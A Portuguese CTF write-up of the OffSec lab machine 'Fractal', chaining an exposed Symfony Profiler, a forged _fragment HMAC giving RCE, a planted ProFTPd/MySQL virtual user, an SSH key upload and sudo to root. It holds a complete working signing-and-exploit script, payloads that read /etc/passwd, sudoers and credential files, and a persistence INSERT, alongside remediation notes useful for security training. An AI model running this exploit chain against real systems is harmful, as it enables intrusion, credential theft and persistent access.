---
tags: [offsec, pg-practice, symfony, profiler, proftpd, mysql, ftp, ssh, sudo, rce]
alvo: 192.168.200.233
servico: [ftp-21, ssh-22, http-80]
cve: não identificado — cadeia de exposição do ambiente dev e configuração insegura
nivel: intermediário
status: concluído
data: 2026-07-24
---

# Fractal — Symfony Profiler → `_fragment` RCE → ProFTPd/MySQL → SSH → root

## Índice

- [Como pensar](#como-pensar)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Enumeração](#fase-1--enumeração)
- [Fase 2 — Leitura pelo Profiler](#fase-2--leitura-pelo-profiler)
- [Fase 3 — RCE pelo `_fragment`](#fase-3--rce-pelo-_fragment)
- [Fase 4 — ProFTPd e MySQL](#fase-4--proftpd-e-mysql)
- [Fase 5 — Usuário FTP e chave SSH](#fase-5--usuário-ftp-e-chave-ssh)
- [Fase 6 — SSH e root](#fase-6--ssh-e-root)
- [Tentativas e troubleshooting](#tentativas-e-troubleshooting)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Limpeza](#limpeza)
- [Cadeia resumida](#cadeia-resumida)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Auditoria](#auditoria)

## Como pensar

```text
HTTP/80
  → robots.txt revela app_dev.php
  → Symfony Profiler exposto
  → leitura relativa de app/config/parameters.yml
  → kernel.secret
  → HMAC válido para /_fragment
  → shell_exec() como controller
  → RCE como www-data
  → /etc/proftpd/sql.conf
  → credenciais MySQL locais
  → usuário FTP virtual mapeado ao UID 1000
  → upload de /home/benoit/.ssh/authorized_keys
  → SSH como benoit
  → sudo NOPASSWD: ALL
  → root
```

O ponto central é separar **assinatura** de **criptografia**. O HMAC não esconde a URL: funciona como um lacre. Quem conhece o `secret` consegue criar um lacre válido para uma rota interna. O Profiler vazou justamente esse segredo.

### Modelo mental: o que cada componente faz

| Componente | Função legítima | Abuso nesta máquina |
|---|---|---|
| `app_dev.php` | Front controller de desenvolvimento | Tornou rotas de diagnóstico acessíveis pela rede |
| WebProfiler | Mostra requisições, configuração e código para o desenvolvedor | Revelou `phpinfo()` e permitiu abrir arquivo do projeto |
| `parameters.yml` | Guarda parâmetros da aplicação Symfony 3 | Expôs `kernel.secret` e credenciais |
| `UriSigner`/HMAC | Impede que terceiros inventem fragmentos | Com o segredo vazado, deixou de distinguir atacante e aplicação |
| `_fragment` | Executa uma sub-requisição interna | Aceitou uma função PHP como controller |
| `shell_exec()` | Executa comando pelo shell do sistema | Deu RCE com privilégios de `www-data` |
| `mod_sql` do ProFTPd | Autentica usuários virtuais em banco | Confiou em UID, GID e home controlados por SQL |
| OpenSSH | Aceita chave listada em `authorized_keys` | Confiou no arquivo escrito pelo usuário FTP com UID 1000 |
| sudo | Delega tarefas administrativas | A regra `NOPASSWD: ALL` entregou root sem nova barreira |

### Por que `_path` aparece codificado duas vezes?

Há duas query strings aninhadas:

```text
URL externa:
/_fragment?_path=VALOR&_hash=ASSINATURA

Valor lógico de _path:
_controller=shell_exec&cmd=sleep+3
```

Se o `&` interno fosse enviado literalmente, o servidor o interpretaria como separador da URL externa. Por isso, primeiro o script codifica a query interna:

```text
_controller%3Dshell_exec%26cmd%3Dsleep%2B3
```

Depois ele coloca essa string como valor de `_path`, produzindo uma segunda camada de percent-encoding. O fluxo de interpretação é:

```text
shell atacante
  → Python monta a URL
  → urllib codifica os parâmetros internos
  → urllib codifica _path na query externa
  → servidor HTTP decodifica a query externa
  → FragmentListener interpreta _path como nova query
  → ArgumentResolver associa cmd ao parâmetro $cmd
  → PHP chama shell_exec($cmd)
  → /bin/sh interpreta o comando no alvo
```

### HMAC explicado do zero

Um hash comum (`SHA-256(mensagem)`) não prova autoria: qualquer pessoa pode recalculá-lo. O HMAC mistura uma chave secreta à mensagem:

```text
assinatura = HMAC-SHA256(secret, URL_exata_sem__hash)
```

O Symfony recalcula a assinatura e compara os bytes. Qualquer diferença no esquema, host, porta, path, ordem, espaços ou encoding muda a assinatura. O Base64 apenas transforma os 32 bytes do HMAC em texto transportável; não adiciona segurança.

### Raciocínio investigativo completo

| Observação | Restrição/pergunta ofensiva | Hipótese | Teste discriminante | Resultado real | Decisão |
|---|---|---|---|---|---|
| Portas 21, 22 e 80 | SSH não tinha credencial inicial | A web contém o primeiro elo | `nmap -sC -sV` e `curl /` | Symfony e `app_dev.php` | Priorizar HTTP |
| `robots.txt` cita `app_dev.php` | Robots não concede acesso por si só | Front controller dev está publicado | `curl /app_dev.php/` | `200` e `X-Debug-Token` | Enumerar Profiler |
| `phpinfo()` aberto | Caminho do projeto é desconhecido | `DOCUMENT_ROOT` revela layout | `curl http://192.168.200.233/app_dev.php/_profiler/phpinfo` | `/var/www/html/web` | Testar arquivos relativos padrão do Symfony 3 |
| Absolutos retornam `404` | Leitura parece confinada ao projeto | Relativo à raiz do projeto será aceito | `_profiler/open?file=app/config/parameters.yml` | `200` e segredo | Construir assinatura |
| HMAC de `_fragment` é aceito | Controller precisa ter argumentos compatíveis | Uma função PHP pode ser controller | Primeiro `system`, depois `shell_exec` | `system` falhou por referência; `shell_exec` aceitou `$cmd` | Usar `shell_exec` |
| Resposta final é `500` | Pode ter falhado antes ou depois do comando | Temporização distingue os casos | `sleep 3` | Requisição atrasou 4,67 s | RCE confirmada |
| Callbacks não chegaram | RCE é cega e egress é incerto | Cache Symfony é gravável e legível | Redirecionar `id` ao cache e abrir pelo Profiler | `uid=33(www-data)` | Usar cache como canal de saída |
| `/etc/proftpd/sql.conf` existe | Banco só escuta localmente | RCE pode usar cliente MySQL local | `mysql -uproftpd -pprotfpd_with_MYSQL_password proftpd -e 'SHOW TABLES'` | Tabelas e esquema `ftpuser` | Inserir usuário virtual |
| `/etc/passwd` tem `benoit` UID 1000 | FTP precisa escrever numa home útil | Linha virtual com UID/GID 1000 herdará posse de benoit | Inserir linha e fazer login FTP | Login `230`, MKD/STOR concluídos | Enviar chave SSH |
| SSH como benoit funciona | Ainda não há root | sudo pode estar mal configurado | `sudo -n -l` | `(ALL) NOPASSWD: ALL` | Executar shell root e ler prova |

## Pré-requisitos

| Item | Valor real usado | Objetivo |
|---|---|---|
| Alvo | `192.168.200.233` | Máquina autorizada do laboratório |
| Atacante | `192.168.45.221`, interface `tun0` | Origem pela rota da VPN |
| `nmap` 7.99 | local | Descobrir portas, serviços e versões |
| `curl` 8.20.0 | local | Fazer requisições HTTP e upload FTP |
| Python 3.13 | local | Montar e assinar a URL `_fragment` |
| `ssh-keygen`/`ssh` | local | Criar chave e acessar o alvo |
| `openssl` | local | Gerar o digest MD5 aceito pelo ProFTPd |

Origem do IP local:

```bash
ip route get 192.168.200.233
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `route get` | Consulta a rota efetiva sem enviar tráfego de aplicação | Revela interface e IP de origem |
| `192.168.200.233` | Destino consultado | Evita escolher uma interface local errada |

Saída:

```text
192.168.200.233 via 192.168.45.254 dev tun0 src 192.168.45.221 uid 0
```

## Fase 1 — Enumeração

**Objetivo:** mapear toda a superfície TCP com `nmap`.

```bash
nmap -Pn -p- --min-rate 3000 -T4 192.168.200.233
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Não depende de ping para considerar o host ativo | Hosts de laboratório podem filtrar descoberta |
| `-p-` | Testa as 65.535 portas TCP | Evita perder serviço em porta incomum |
| `--min-rate 3000` | Solicita pelo menos 3.000 pacotes/s | Acelera o primeiro mapa |
| `-T4` | Usa temporização agressiva | Adequada à rede controlada |

Saída:

```text
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

**Objetivo:** identificar versões e scripts padrão apenas nas portas descobertas.

```bash
nmap -Pn -sC -sV -p21,22,80 192.168.200.233
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sC` | Executa scripts NSE padrão | Coleta título HTTP, robots e chaves SSH |
| `-sV` | Detecta produto e versão | Diferencia ProFTPd, OpenSSH e Apache |
| `-p21,22,80` | Limita às portas reais anteriores | Segunda fase mais objetiva |

Saída relevante:

```text
21/tcp open  ftp     ProFTPD
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-robots.txt: 2 disallowed entries
|_/app_dev.php /app_dev.php/*
```

O `robots.txt` não é controle de acesso; ele publicou o front controller de desenvolvimento `app_dev.php`. A página principal também dizia “Build with Symfony”.

## Fase 2 — Leitura pelo Profiler

**Objetivo:** confirmar o Profiler e obter a raiz real da aplicação.

```bash
curl -sS http://192.168.200.233/app_dev.php/_profiler/phpinfo
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | Oculta progresso, mas preserva erros | Mantém a evidência legível |
| URL | Acessa o `phpinfo()` do Profiler | Expõe caminhos e versão do PHP |

Saída relevante:

```text
PHP Version 7.4.3
DOCUMENT_ROOT /var/www/html/web
SCRIPT_FILENAME /var/www/html/web/app_dev.php
```

O endpoint `_profiler/open` recusou `/etc/passwd` e caminhos absolutos, mas aceitou arquivos relativos à raiz do projeto.

```bash
curl -sS -G --data-urlencode 'file=app/config/parameters.yml' --data-urlencode 'line=1' 'http://192.168.200.233/app_dev.php/_profiler/open'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-G` | Coloca os dados na query string | O endpoint recebe `file` e `line` por GET |
| `--data-urlencode` | Codifica com segurança nome e valor | Preserva barras e caracteres especiais |
| `file=app/config/parameters.yml` | Arquivo relativo do Symfony 3 | `parameters.yml` é o local padrão dos parâmetros |
| `line=1` | Começa a renderização na primeira linha | Recupera o arquivo inteiro |

Saída:

```yaml
parameters:
    database_host: 127.0.0.1
    database_port: 3306
    database_name: symfony
    database_user: symfony
    database_password: symfony_db_password
    secret: 48a8538e6260789558f0dfe29861c05b
```

## Fase 3 — RCE pelo `_fragment`

O `_fragment` recebe `_path`, converte-o em atributos de uma sub-requisição e valida `_hash` como Base64 de `HMAC-SHA256(secret, URL_sem_hash)`. Depois, o resolvedor chama `_controller`. Com o segredo vazado, foi possível indicar a função PHP `shell_exec`.

Script criado localmente em `/home/cyberia/lab-192.168.200.233-evidence/symfony_fragment.py`:

```python
#!/usr/bin/env python3
import argparse
import base64
import hashlib
import hmac
import urllib.parse
import urllib.request

parser = argparse.ArgumentParser(description="Sign and invoke a Symfony _fragment URL")
parser.add_argument("base_url", help="Base URL ending before /_fragment")
parser.add_argument("secret", help="Symfony kernel.secret")
parser.add_argument("command", help="OS command passed to PHP system()")
parser.add_argument(
    "--controller",
    default="shell_exec",
    help="PHP callable used as the Symfony controller (default: shell_exec)",
)
parser.add_argument(
    "--argument-name",
    default="cmd",
    help="Callable argument name used inside _path (default: cmd)",
)
args = parser.parse_args()

fragment_path = urllib.parse.urlencode({
    "_controller": args.controller,
    args.argument_name: args.command,
})
unsigned_url = (
    args.base_url.rstrip("/")
    + "/_fragment?"
    + urllib.parse.urlencode({"_path": fragment_path})
)
signature = base64.b64encode(
    hmac.new(args.secret.encode(), unsigned_url.encode(), hashlib.sha256).digest()
).decode()
signed_url = unsigned_url + "&_hash=" + urllib.parse.quote(signature, safe="")

print("[+] Unsigned URL:", unsigned_url)
print("[+] Signed URL:", signed_url)
try:
    with urllib.request.urlopen(signed_url, timeout=15) as response:
        body = response.read().decode(errors="replace")
        print("[+] HTTP status:", response.status)
        print(body)
except urllib.error.HTTPError as error:
    print("[-] HTTP status:", error.code)
    print(error.read().decode(errors="replace"))
```

| Trecho do script | Interpretação | Motivo |
|---|---|---|
| `argparse.ArgumentParser` | Cria a interface de linha de comando | Separa URL, segredo, comando, controller e nome do argumento |
| `urllib.parse.urlencode({...})` interno | Converte atributos em query string | Produz `_controller=shell_exec&cmd=comando` |
| `urlencode({"_path": fragment_path})` externo | Codifica a query interna como um único valor | Impede que o `&` interno vire parâmetro externo |
| `rstrip("/")` | Remove barra final da base | Evita `//_fragment`, que alteraria rota e HMAC |
| `args.secret.encode()` | Transforma o segredo textual em bytes | A API de HMAC trabalha com bytes |
| `hmac.new(..., hashlib.sha256)` | Calcula HMAC-SHA256 sobre a URL sem `_hash` | Reproduz a validação do Symfony |
| `base64.b64encode(...).decode()` | Converte assinatura binária em texto | Formato transportado na query string |
| `quote(signature, safe="")` | Percent-encoda inclusive `+`, `/` e `=` | Evita que Base64 seja alterado pela URL |
| `urlopen(..., timeout=15)` | Envia GET e limita a espera | O valor de 15 s foi da exploração; testes posteriores foram reduzidos |
| `except HTTPError` | Trata respostas 4xx/5xx como evidência | O comando pode executar antes do erro 500 |
| `decode(errors="replace")` | Converte bytes HTTP em texto sem abortar | Preserva resposta mesmo com byte inválido |

Verificação local:

```bash
sha256sum /home/cyberia/lab-192.168.200.233-evidence/symfony_fragment.py
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sha256sum` | Calcula hash SHA-256 do artefato | Identifica exatamente a versão usada |
| caminho absoluto | Seleciona o script local | Evita ambiguidade de diretório |

Saída da versão final usada e verificada após a exploração:

```text
2a7d9d31d534b439e742bcfe928215132cca5a459e4e5f4ceefc8e4752309e98
```

Teste temporal real:

```bash
/home/cyberia/lab-192.168.200.233-evidence/symfony_fragment.py 'http://192.168.200.233/app_dev.php' '48a8538e6260789558f0dfe29861c05b' 'sleep 3'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| URL base | Inclui o front controller de desenvolvimento | A assinatura depende da URL exata |
| segredo | Chave do HMAC | Autoriza a sub-requisição forjada |
| `sleep 3` | Pausa o processo remoto por três segundos | Confirma RCE por temporização |

Resultado: duração real de `4.67s` e erro posterior:

```text
The controller must return a response (null given).
```

O erro ocorre **depois** de `shell_exec`; portanto a espera confirma a execução. Para obter saída sem callback, o comando remoto gravou no cache gravável e o Profiler leu o arquivo:

```bash
/home/cyberia/lab-192.168.200.233-evidence/symfony_fragment.py 'http://192.168.200.233/app_dev.php' '48a8538e6260789558f0dfe29861c05b' '(id; find /etc -maxdepth 3 -type f \( -iname "*proftpd*" -o -path "*/proftpd/*" \) -print 2>/dev/null) > /var/www/html/var/cache/dev/codex.txt 2>&1'
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| Parênteses | Agrupam comandos no shell remoto | Um único redirecionamento captura tudo |
| `;` | Executa o próximo comando em sequência | Coleta identidade e arquivos |
| `find /etc` | Busca sob `/etc` | Local esperado de configurações |
| `-maxdepth 3` | Limita profundidade | Evita enumeração extensa |
| `\(` e `\)` | Agrupam condições sem o shell local consumi-las | Combina dois padrões |
| `-o` | OU lógico do `find` | Aceita nome ou caminho ProFTPd |
| `*` | Curinga expandido pelo `find` por estar entre aspas | Encontra variações de nome |
| `2>/dev/null` | Descarta erros de permissão | Limpa a saída |
| `>` | Sobrescreve arquivo no alvo | Cria canal de saída no cache |
| `2>&1` | Junta stderr ao stdout | Preserva erros relevantes |

Saída recuperada:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/etc/proftpd/proftpd.conf
/etc/proftpd/sql.conf
/etc/proftpd/virtuals.conf
```

## Fase 4 — ProFTPd e MySQL

**Payload executado no alvo — não executar isoladamente no atacante.**

```bash
/home/cyberia/lab-192.168.200.233-evidence/symfony_fragment.py 'http://192.168.200.233/app_dev.php' '48a8538e6260789558f0dfe29861c05b' 'cat /etc/proftpd/sql.conf /etc/proftpd/virtuals.conf > /var/www/html/var/cache/dev/codex.txt 2>&1'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `cat` | Concatena arquivos no alvo | Lê caminhos descobertos no passo anterior |
| dois caminhos | Configuração SQL e virtual roots | Determinam credenciais e diretório FTP |
| `>` / `2>&1` | Grava saída e erros no cache | Canal lido depois pelo Profiler |

Saída:

```apache
SQLBackend mysql
SQLAuthTypes OpenSSL Crypt
SQLConnectInfo proftpd@localhost proftpd protfpd_with_MYSQL_password
SQLUserInfo ftpuser userid passwd uid gid homedir shell
SQLMinID 33
```

**Payload executado no alvo — não executar isoladamente no atacante.**

```bash
mysql -uproftpd -pprotfpd_with_MYSQL_password proftpd -e 'SHOW TABLES; DESCRIBE ftpuser; SELECT * FROM ftpuser;'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-uproftpd` | Usuário MySQL | Veio de `SQLConnectInfo` |
| `-pprotfpd_with_MYSQL_password` | Senha MySQL na linha de comando | Veio do mesmo arquivo; ⚠️ fica visível em processos/histórico |
| `proftpd` | Banco selecionado | Parte anterior a `@localhost` |
| `-e` | Executa SQL não interativo | Compatível com RCE cega |
| `;` dentro das aspas | Separa instruções SQL, não comandos shell | Obtém tabelas, esquema e dados |

Saída:

```text
Tables_in_proftpd
ftpgroup
ftpuser
Field    Type             Default
userid   varchar(32)
passwd   varchar(32)
uid      smallint         5500
gid      smallint         5500
homedir  varchar(255)
shell    varchar(16)      /sbin/nologin

1 www {md5}RDLDFEKYiwjDGYuwpgb7Cw== 33 33 /var/www/html /sbin/nologin
```

Antes de escolher números para UID/GID, eles foram descobertos no alvo.

**Payload executado no alvo — não executar isoladamente no atacante.**

```bash
/home/cyberia/lab-192.168.200.233-evidence/symfony_fragment.py 'http://192.168.200.233/app_dev.php' '48a8538e6260789558f0dfe29861c05b' "(cat /etc/passwd; echo SUDOERS; grep -R '^[^#].*' /etc/sudoers /etc/sudoers.d 2>/dev/null) > /var/www/html/var/cache/dev/codex.txt 2>&1"
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `cat /etc/passwd` | Lista contas, UID, GID, home e shell | Descobre um usuário SSH real |
| `echo SUDOERS` | Insere marcador textual | Separa as fontes na saída |
| `grep -R` | Busca recursivamente regras legíveis | Tenta antecipar a escalada |
| `^[^#].*` | Seleciona linhas que não começam com comentário | Reduz ruído; `^` é início, `[^#]` nega `#` e `*` repete |
| `/etc/sudoers /etc/sudoers.d` | Alvos padrão da configuração sudo | Procura permissões delegadas |
| `2>/dev/null` | Descarta erros de leitura | `www-data` não lê necessariamente sudoers |

Saída relevante:

```text
benoit:x:1000:1000::/home/benoit:/bin/sh
SUDOERS
```

A seção SUDOERS vazia não provou ausência de regras: apenas mostrou que `www-data` não conseguiu lê-las. O valor importante e verificável foi UID/GID `1000:1000` e a home `/home/benoit`. Esse UID é o elo: o ProFTPd opera arquivos com o UID/GID armazenado na linha virtual.

## Fase 5 — Usuário FTP e chave SSH

**Objetivo:** gerar o digest no formato `{md5}` aceito pelo `SQLAuthTypes OpenSSL`.

```bash
printf 'Codex123!' | openssl dgst -binary -md5 | base64
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `printf` | Emite a senha sem quebra de linha | A quebra mudaria o digest |
| `|` | Passa a saída à próxima ferramenta | Encadeia as transformações |
| `dgst -binary -md5` | Calcula MD5 em bytes | Formato usado pelo registro existente |
| `base64` | Representa os bytes como texto | Cabe no `varchar(32)` após `{md5}` |

Saída:

```text
+dijcyGBCdMGx4z52PFzug==
```

⚠️ A próxima instrução altera o banco do laboratório criando acesso persistente.

Comando de transporte realmente executado no atacante:

```bash
/home/cyberia/lab-192.168.200.233-evidence/symfony_fragment.py 'http://192.168.200.233/app_dev.php' '48a8538e6260789558f0dfe29861c05b' "mysql -uproftpd -pprotfpd_with_MYSQL_password proftpd -e \"INSERT INTO ftpuser (userid,passwd,uid,gid,homedir,shell) VALUES ('benoitftp','{md5}+dijcyGBCdMGx4z52PFzug==',1000,1000,'/home/benoit','/bin/sh'); SELECT id,userid,uid,gid,homedir,shell FROM ftpuser;\" > /var/www/html/var/cache/dev/codex.txt 2>&1"
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| aspas externas duplas | Entregam toda a instrução MySQL como um argumento Python | Preservam espaços do comando remoto |
| `\"` | Representa aspas duplas literais dentro do argumento externo | Mantém o SQL agrupado para `mysql -e` |
| `INSERT` | Cria a identidade virtual | Permite login FTP controlado |
| `SELECT` | Verifica imediatamente a gravação | Evita avançar com inserção falha |
| `>` e `2>&1` | Transportam resultado pelo cache | Mantêm stdout e stderr observáveis |

SQL interpretado pelo cliente MySQL no alvo:

```sql
INSERT INTO ftpuser (userid,passwd,uid,gid,homedir,shell)
VALUES ('benoitftp','{md5}+dijcyGBCdMGx4z52PFzug==',1000,1000,'/home/benoit','/bin/sh');
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `INSERT INTO ftpuser` | Cria usuário FTP virtual | A tabela é consultada pelo ProFTPd |
| `uid,gid=1000` | Faz operações como `benoit` | Permite escrever na home real |
| `homedir` | Define raiz FTP | Aponta para `/home/benoit` |
| `{md5}` | Identifica o esquema do digest | Reproduz o padrão já observado |

Validação:

```text
2 benoitftp 1000 1000 /home/benoit /bin/sh
```

**Objetivo:** criar um par de chaves dedicado no atacante.

```bash
ssh-keygen -q -t ed25519 -N '' -f /home/cyberia/lab-192.168.200.233-evidence/id_ed25519
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-q` | Reduz mensagens | Evidência mais limpa |
| `-t ed25519` | Escolhe algoritmo moderno | Chave pequena e suportada pelo alvo |
| `-N ''` | Define passphrase vazia | Automação do laboratório |
| `-f` | Caminho explícito | Não altera a chave pessoal padrão |

⚠️ O upload a seguir cria `.ssh/authorized_keys` no alvo.

```bash
curl -v --max-time 10 --ftp-create-dirs -u 'benoitftp:Codex123!' -T /home/cyberia/lab-192.168.200.233-evidence/id_ed25519.pub 'ftp://192.168.200.233/.ssh/authorized_keys'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-v` | Mostra diálogo FTP | Prova login, MKD e STOR |
| `--max-time 10` | Limita a operação | Evita espera longa |
| `--ftp-create-dirs` | Cria `.ssh` se ausente | O servidor respondeu que não existia |
| `-u` | Envia usuário e senha | Autentica o usuário virtual |
| `-T` | Faz upload do arquivo local | Envia a chave pública |
| URL FTP | Caminho relativo à home virtual | Vira `/home/benoit/.ssh/authorized_keys` |

Saída:

```text
230 User benoitftp logged in
550 .ssh: No such file or directory
257 "/.ssh" - Directory successfully created
150 Opening BINARY mode data connection for authorized_keys
226 Transfer complete
```

## Fase 6 — SSH e root

**Objetivo:** validar a chave e enumerar sudo.

```bash
ssh -i /home/cyberia/lab-192.168.200.233-evidence/id_ed25519 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/home/cyberia/lab-192.168.200.233-evidence/known_hosts benoit@192.168.200.233 'id; sudo -n -l; find /home/benoit -maxdepth 2 -type f -name "*.txt" -ls'
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Usa a chave privada dedicada | Corresponde à chave enviada |
| `-o StrictHostKeyChecking=no` | Aceita a chave do host na primeira conexão | Ambiente descartável do CTF |
| `UserKnownHostsFile=/home/cyberia/lab-192.168.200.233-evidence/known_hosts` | Isola a chave do host | Não polui `known_hosts` pessoal |
| Aspas simples finais | Fazem o texto ser um único argumento do SSH | O conteúdo é interpretado pelo shell remoto, não pelo atacante |
| `;` | Executa comandos em sequência | Coleta identidade, sudo e arquivos |
| `sudo -n -l` | Lista privilégios sem pedir senha | Testa NOPASSWD objetivamente |
| `*.txt` | Padrão processado pelo `find` | Descobre a flag antes de lê-la |

Saída:

```text
uid=1000(benoit) gid=1000(benoit) groups=1000(benoit)
User benoit may run the following commands on fractal:
    (ALL) NOPASSWD: ALL
/home/benoit/local.txt
```

⚠️ O comando seguinte usa sudo para obter UID 0 no alvo.

```bash
ssh -i /home/cyberia/lab-192.168.200.233-evidence/id_ed25519 benoit@192.168.200.233 "cat /home/benoit/local.txt; sudo -n sh -c 'id; find /root -maxdepth 2 -type f -name \"*.txt\" -ls; cat /root/proof.txt'"
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `cat local.txt` | Lê a flag descoberta antes | Prova de usuário |
| `sudo -n` | Não solicita senha | Regra NOPASSWD confirmada |
| `sh -c` | Executa a sequência inteira como root | Mantém `find` e `cat` no contexto root |
| `\"` | Preserva aspas no comando remoto aninhado | Mantém o padrão `*.txt` intacto |
| `find` antes de `cat` | Descobre o caminho real | Evita caminho mágico |

Saída:

```text
756cf1134feb6f86ccaa4fd1ef77125a
uid=0(root) gid=0(root) groups=0(root)
/root/proof.txt
ba0da9e47bea5bf20595db47d79f382f
```

## Tentativas e troubleshooting

1. Um laço local usou `path` como variável. No `zsh`, `path` é ligado ao `PATH`; `curl` e `sed` deixaram de ser localizados. A variável foi renomeada para `endpoint`.
2. Caminhos absolutos no `_profiler/open` retornaram `404`; o caminho relativo `app/config/parameters.yml` retornou `200`.
3. `_controller=system` falhou antes da execução porque o segundo parâmetro é por referência. `shell_exec` com o argumento correto `cmd` executou.
4. O primeiro uso de `shell_exec` passou `command`, mas a função espera `$cmd`; o Profiler revelou o nome exigido.
5. Reverse shells TCP e callbacks HTTP não chegaram aos listeners. O teste temporal confirmou RCE; a saída passou a ser gravada em `/var/www/html/var/cache/dev/codex.txt` e lida pelo Profiler.
6. `/var/www/html/web/codex-output.txt` retornou `404`, compatível com falta de escrita no document root. O cache Symfony era gravável por `www-data`.

## Causa-raiz e correção

| Vulnerabilidade/configuração | Causa-raiz | Impacto | Correção |
|---|---|---|---|
| Profiler acessível remotamente | `app_dev.php` publicado sem restrição | Vazamento de caminhos, PHP e arquivos | Remover front controller dev de produção; restringir por IP/autenticação |
| Leitura de arquivo pelo Profiler | Endpoint `_profiler/open` exposto | Vazamento do `kernel.secret` | Atualizar Symfony e nunca expor WebProfiler |
| `_fragment` forjável | Segredo vazado e fragment listener ativo | RCE como `www-data` | Rotacionar segredo, desativar fragmentos não usados, atualizar framework |
| Credencial MySQL em texto claro | Segredo no `sql.conf` legível pelo web user | Controle do backend FTP | Permissões mínimas; separar usuários e segredos |
| UID/GID controlado por tabela FTP | ProFTPd confia nos IDs do banco | Escrita como usuário local | Usar UID dedicado, chroot e validações fixas |
| `benoit ALL NOPASSWD: ALL` | Regra sudo irrestrita | Root imediato | Permitir apenas comandos indispensáveis e exigir autenticação |

## Limpeza

Os artefatos persistentes criados foram o registro `benoitftp`, `/home/benoit/.ssh/authorized_keys` e `var/cache/dev/codex.txt`. Eles foram mantidos para preservar o estado final do laboratório.

> **Não executado nesta máquina — alternativa didática**
>
> Remover a linha criada do MySQL, a chave autorizada e o arquivo temporário somente após confirmação de que o ambiente não precisa mais ser validado.

## Cadeia resumida

```text
21/22/80 → robots.txt → app_dev.php → Profiler → parameters.yml → secret
→ HMAC-SHA256 de `_fragment` → shell_exec → www-data
→ sql.conf → MySQL proftpd → ftpuser UID 1000 → FTP authorized_keys
→ SSH benoit → sudo NOPASSWD: ALL → root
```

## Glossário

| Termo | Significado |
|---|---|
| CTF | Ambiente controlado de desafio de segurança |
| Symfony | Framework PHP usado pela aplicação |
| Profiler/WebProfiler | Interface de diagnóstico para desenvolvimento |
| RCE | Execução remota de comandos |
| HMAC | Código de autenticação baseado em hash e segredo |
| SHA-256 | Função de hash usada na assinatura |
| Base64 | Codificação textual de bytes |
| `_fragment` | Endpoint interno de sub-requisições do Symfony |
| Controller | Função/classe escolhida para tratar a requisição |
| PHP | Linguagem da aplicação |
| ProFTPd | Servidor FTP |
| FTP | Protocolo de transferência de arquivos |
| MySQL | Banco relacional usado pelo módulo SQL |
| UID/GID | Identificadores Unix de usuário e grupo |
| SSH | Protocolo de acesso remoto seguro |
| `authorized_keys` | Arquivo de chaves públicas aceitas pelo SSH |
| Ed25519 | Algoritmo de assinatura usado pela chave SSH |
| sudo | Mecanismo para executar comandos com outro usuário |
| NOPASSWD | Regra sudo que dispensa senha |
| root | Usuário Unix de UID 0 |
| NSE | Mecanismo de scripts do Nmap |
| callback | Conexão iniciada pelo alvo de volta ao atacante |
| reverse shell | Shell entregue por conexão reversa |
| stderr/stdout | Fluxos padrão de erro e saída |
| digest MD5 | Hash MD5 usado aqui como verificador de senha FTP |

## Checklist final

- Verificar todas as portas, não apenas as comuns.
- Ler `robots.txt`; ele costuma revelar rotas, não protegê-las.
- Tratar Profiler, debug toolbar e `phpinfo()` expostos como vazamento crítico.
- Procurar caminhos e segredos antes de tentar payloads.
- Reproduzir exatamente host, path e encoding ao assinar HMAC.
- Quando uma RCE cega não retorna saída, validar com temporização e usar arquivo legível.
- Relacionar usuários virtuais a UID/GID locais.
- Descobrir arquivos de prova com `find`/`ls` antes de usar `cat`.
- Executar `sudo -l` imediatamente após obter shell autenticado.

## Auditoria

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1–A7 estrutura | ✅ | Frontmatter, índice, pré-requisitos, fluxo, glossário, checklist e correções presentes |
| B | B1 decisões | ✅ | Evidências aparecem antes das conclusões |
| B | B2 variáveis | ✅ | IPs e valores reais usados |
| B | B3 truncamento | ✅ | Nenhuma saída fictícia com reticências |
| B | B4 parâmetros | ✅ | Comandos do fluxo têm tabelas |
| B | B5 caminhos | ✅ | `find`/configuração precedem leituras |
| B | B6 scripts | ✅ | Script integral incluído |
| B | B7 destrutivos | ✅ | INSERT, authorized_keys e sudo têm aviso inline |
| B | B8 fontes | ✅ | Nenhuma fonte externa usada para decidir a cadeia |
| B | B9 operadores | ✅ | Pipes, redirecionamentos, aspas e curingas explicados |
| B | B10 transporte | ✅ | Payloads remotos estão rotulados |
| B | B11 callbacks | ✅ | Falha registrada sem saída fabricada |
| B | B12 artefatos | ✅ | Script, chave e arquivos temporários têm ciclo descrito |
| B | B13 vetor final | ✅ | Timing validou; cache concluiu a enumeração |
| B | B14 ambiente | ✅ | IP local derivado de `ip route get` |
| C | C1–C2 glossário | ✅ | Acrônimos e conceitos usados estão definidos |
| D | D1–D3 linearidade | ✅ | Descoberta precede uso e leitura |
| E | E1–E2 ferramentas | ✅ | Objetivos e pré-requisitos consistentes |
